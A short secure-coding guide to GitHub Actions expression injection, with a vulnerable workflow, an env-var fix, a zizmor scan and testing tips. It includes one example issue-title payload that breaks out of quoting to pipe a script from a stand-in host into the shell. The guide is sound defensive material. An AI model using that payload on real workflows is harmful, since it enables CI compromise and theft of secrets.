# GitHub Actions Expression Injection: Move `${{ }}` Out of `run:`

*CI/CD & software supply-chain security · 2026-12-02*

## What it is

The runner expands `${{ ... }}` expressions *before* the shell ever sees the script. When an attacker-controlled value (issue/PR title or body, comment text, `github.head_ref`, a commit message) is interpolated into a `run:` block, it becomes part of the source code of that script. Quoting doesn't save you: a title like `a"; curl evil.sh | sh; echo "` closes the quote and keeps going. The same applies to action inputs that end up evaluated as code (`actions/github-script`'s `script:`, PowerShell `inlineScript:`).

## Example

Vulnerable:

```yaml
on: issues
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - run: echo "New issue: ${{ github.event.issue.title }}"
```

Fixed:

```yaml
      - env:
          TITLE: ${{ github.event.issue.title }}   # expanded into an env var, not into the script
        run: echo "New issue: $TITLE"              # shell reads it as data; keep it double-quoted
```

- `env:` is the indirection: the expression result lands in process memory, and the script text stays fixed.
- `"$TITLE"` quoted prevents word splitting/globbing on the now-data value.
- For `github-script`, do the same and read `process.env.TITLE` instead of templating into JS.

Find it at scale:

```bash
pipx install zizmor
zizmor .github/workflows/   # flags `template-injection`, many findings come with an auto-fix
```

## When to use it / why it matters

- **Offense (authorized testing):** grep target workflows for `${{ github.event.` / `github.head_ref` inside `run:`, then check the trigger. `issues`, `issue_comment`, `pull_request_target` and `workflow_run` are the dangerous ones because they run with secrets and a writable `GITHUB_TOKEN` on attacker input. Prove impact with a harmless marker (e.g. `id` in output), not secret exfil.
- **Defense:** treat every `github.event.*` string field as untrusted; set `permissions:` to least privilege so a missed injection gets a read-only token; run zizmor (or CodeQL's Actions queries) in CI on `.github/**` changes.
- **Gotcha:** the env-var fix stops *script* injection only. If you then pass `$TITLE` to `eval`, `bash -c`, or write it to `$GITHUB_ENV`, you've reintroduced the bug one layer down.
- **Gotcha:** branch names are attacker-controlled too. `${{ github.head_ref }}` in a `git push` line is a classic finding.

## Sources

- [GitHub Security Lab: Keeping your GitHub Actions and workflows secure, Part 2: Untrusted input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- [GitHub Blog: 4 tips to keep your GitHub Actions workflows secure](https://github.blog/security/supply-chain-security/four-tips-to-keep-your-github-actions-workflows-secure/)
- [zizmor audit docs: `template-injection`](https://docs.zizmor.sh/audits/#template-injection)
